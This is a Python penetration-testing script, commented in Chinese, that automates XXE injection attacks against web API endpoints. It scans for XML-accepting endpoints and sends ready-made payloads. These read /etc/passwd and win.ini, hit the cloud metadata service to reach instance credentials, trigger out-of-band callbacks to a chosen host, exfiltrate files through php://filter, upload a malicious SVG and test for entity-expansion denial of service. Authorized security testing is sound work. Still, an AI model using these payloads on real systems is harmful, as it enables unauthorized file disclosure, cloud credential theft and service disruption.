#!/usr/bin/env python3
"""在授权评估中测试 XXE 注入漏洞的代理。"""

import requests
import json
import sys
import argparse
import urllib3
from datetime import datetime
from urllib.parse import urljoin
import defusedxml.ElementTree as safe_ET

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

XXE_PAYLOADS = {
    "file_read_linux": '''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root><search>&xxe;</search></root>''',

    "file_read_windows": '''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">
]>
<root><search>&xxe;</search></root>''',

    "ssrf_metadata": '''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<root><search>&xxe;</search></root>''',

    "oob_http": '''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://{callback}/xxe-test">
]>
<root><search>&xxe;</search></root>''',

    "oob_parameter_entity": '''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://{callback}/xxe-param">
  %xxe;
]>
<root><search>test</search></root>''',

    "php_filter": '''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
]>
<root><search>&xxe;</search></root>''',

    "billion_laughs_check": '''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;">
]>
<root><search>&lol3;</search></root>''',
}


def detect_xml_endpoints(base_url, token=None):
    """测试端点是否接受 XML Content-Type。"""
    print("[*] 正在检测接受 XML 的端点...")
    headers = {"Content-Type": "application/xml"}
    if token:
        headers["Authorization"] = f"Bearer {token}"
    xml_test = '<?xml version="1.0"?><root><test>hello</test></root>'
    endpoints = ["/api/search", "/api/users", "/api/data", "/api/import",
                 "/api/upload", "/ws/service", "/soap", "/xml"]
    xml_endpoints = []
    for ep in endpoints:
        url = urljoin(base_url, ep)
        try:
            resp = requests.post(url, headers=headers, data=xml_test, timeout=10, verify=False)
            if resp.status_code not in (404, 405, 415):
                xml_endpoints.append({"endpoint": ep, "status": resp.status_code})
                print(f"  [+] {ep}: 接受 XML（状态码 {resp.status_code}）")
        except requests.RequestException:
            continue
    return xml_endpoints


def test_content_type_switch(base_url, endpoint, token=None):
    """测试 JSON 端点是否同时接受 XML。"""
    print(f"\n[*] 正在测试 {endpoint} 上的 Content-Type 切换...")
    json_headers = {"Content-Type": "application/json"}
    xml_headers = {"Content-Type": "application/xml"}
    if token:
        json_headers["Authorization"] = f"Bearer {token}"
        xml_headers["Authorization"] = f"Bearer {token}"
    url = urljoin(base_url, endpoint)
    try:
        json_resp = requests.post(url, headers=json_headers,
                                   json={"search": "test"}, timeout=10, verify=False)
        xml_resp = requests.post(url, headers=xml_headers,
                                  data='<?xml version="1.0"?><root><search>test</search></root>',
                                  timeout=10, verify=False)
        if xml_resp.status_code not in (415, 400, 404):
            print(f"  [!] 端点同时接受 JSON（{json_resp.status_code}）和 XML（{xml_resp.status_code}）")
            return True
    except requests.RequestException:
        pass
    return False


def test_xxe_payloads(base_url, endpoint, token=None, callback=None):
    """使用 XXE Payload 测试端点。"""
    print(f"\n[*] 正在对 {endpoint} 测试 XXE Payload...")
    findings = []
    headers = {"Content-Type": "application/xml"}
    if token:
        headers["Authorization"] = f"Bearer {token}"
    url = urljoin(base_url, endpoint)

    file_indicators = {
        "file_read_linux": ["root:", "/bin/bash", "/bin/sh", "nobody:"],
        "file_read_windows": ["[fonts]", "[extensions]", "for 16-bit"],
        "ssrf_metadata": ["ami-id", "instance-id", "security-credentials"],
        "php_filter": ["cm9vd", "L2Jpbi9"],  # base64 片段
    }

    for name, payload in XXE_PAYLOADS.items():
        if "{callback}" in payload:
            if callback:
                payload = payload.replace("{callback}", callback)
            else:
                continue
        try:
            resp = requests.post(url, headers=headers, data=payload, timeout=15, verify=False)
            indicators = file_indicators.get(name, [])
            matched = [ind for ind in indicators if ind in resp.text]
            if matched:
                findings.append({
                    "type": "XXE_CONFIRMED", "payload_name": name,
                    "endpoint": endpoint, "indicators": matched,
                    "severity": "CRITICAL",
                })
                print(f"  [!] XXE 已确认 ({name}): {matched}")
            elif resp.status_code == 200 and "error" not in resp.text.lower()[:200]:
                if name.startswith("oob"):
                    findings.append({
                        "type": "XXE_OOB_SENT", "payload_name": name,
                        "endpoint": endpoint, "severity": "HIGH",
                        "detail": "OOB Payload 已发送 - 请检查回调服务器",
                    })
                    print(f"  [?] OOB Payload 已发送 ({name}) - 请检查回调服务器")
        except requests.RequestException as e:
            if "timed out" in str(e) and name == "billion_laughs_check":
                findings.append({
                    "type": "XXE_DOS_POSSIBLE", "payload_name": name,
                    "endpoint": endpoint, "severity": "HIGH",
                })
                print(f"  [!] 实体扩展可能导致 DoS（请求超时）")
    return findings


def test_svg_upload(base_url, upload_endpoint, token):
    """测试 SVG 文件上传中的 XXE。"""
    print(f"\n[*] 正在测试 {upload_endpoint} 上的 SVG 上传 XXE...")
    svg_xxe = '''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/hostname">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="200">
  <text x="0" y="20">&xxe;</text>
</svg>'''
    headers = {"Authorization": f"Bearer {token}"}
    url = urljoin(base_url, upload_endpoint)
    try:
        files = {"file": ("xxe.svg", svg_xxe, "image/svg+xml")}
        resp = requests.post(url, headers=headers, files=files, timeout=15, verify=False)
        if resp.status_code in (200, 201):
            print(f"  [+] SVG 上传成功（状态码 {resp.status_code}）")
            return [{"type": "SVG_XXE_UPLOAD", "endpoint": upload_endpoint,
                      "status": resp.status_code, "severity": "HIGH"}]
    except requests.RequestException as e:
        print(f"  [-] 错误: {e}")
    return []


def verify_safe_parsing(xml_string):
    """演示使用 defusedxml 进行安全 XML 解析。"""
    try:
        safe_ET.fromstring(xml_string)
        return True
    except Exception as e:
        print(f"  [+] defusedxml 正确地阻断了: {type(e).__name__}")
        return False


def generate_report(findings, output_path):
    """生成 XXE 评估报告。"""
    report = {
        "assessment_date": datetime.now().isoformat(),
        "total_findings": len(findings),
        "by_type": {},
        "findings": findings,
    }
    for f in findings:
        t = f.get("type", "UNKNOWN")
        report["by_type"][t] = report["by_type"].get(t, 0) + 1
    with open(output_path, "w") as fh:
        json.dump(report, fh, indent=2)
    print(f"\n[*] 报告: {output_path} | 发现数: {len(findings)}")


def main():
    parser = argparse.ArgumentParser(description="XXE 注入测试代理")
    parser.add_argument("base_url", help="目标的基础 URL")
    parser.add_argument("--token", help="用于认证的 Bearer 令牌")
    parser.add_argument("--endpoint", default="/api/search", help="要测试的 XML 端点")
    parser.add_argument("--callback", help="OOB 回调服务器（例如 abc123.oast.fun）")
    parser.add_argument("--upload-endpoint", help="SVG 上传端点")
    parser.add_argument("-o", "--output", default="xxe_report.json")
    args = parser.parse_args()

    print(f"[*] XXE 注入评估: {args.base_url}")
    findings = []
    xml_eps = detect_xml_endpoints(args.base_url, args.token)
    test_content_type_switch(args.base_url, args.endpoint, args.token)
    findings.extend(test_xxe_payloads(args.base_url, args.endpoint, args.token, args.callback))
    for ep in xml_eps:
        if ep["endpoint"] != args.endpoint:
            findings.extend(test_xxe_payloads(args.base_url, ep["endpoint"], args.token, args.callback))
    if args.upload_endpoint:
        findings.extend(test_svg_upload(args.base_url, args.upload_endpoint, args.token))
    verify_safe_parsing(XXE_PAYLOADS["file_read_linux"])
    generate_report(findings, args.output)


if __name__ == "__main__":
    main()
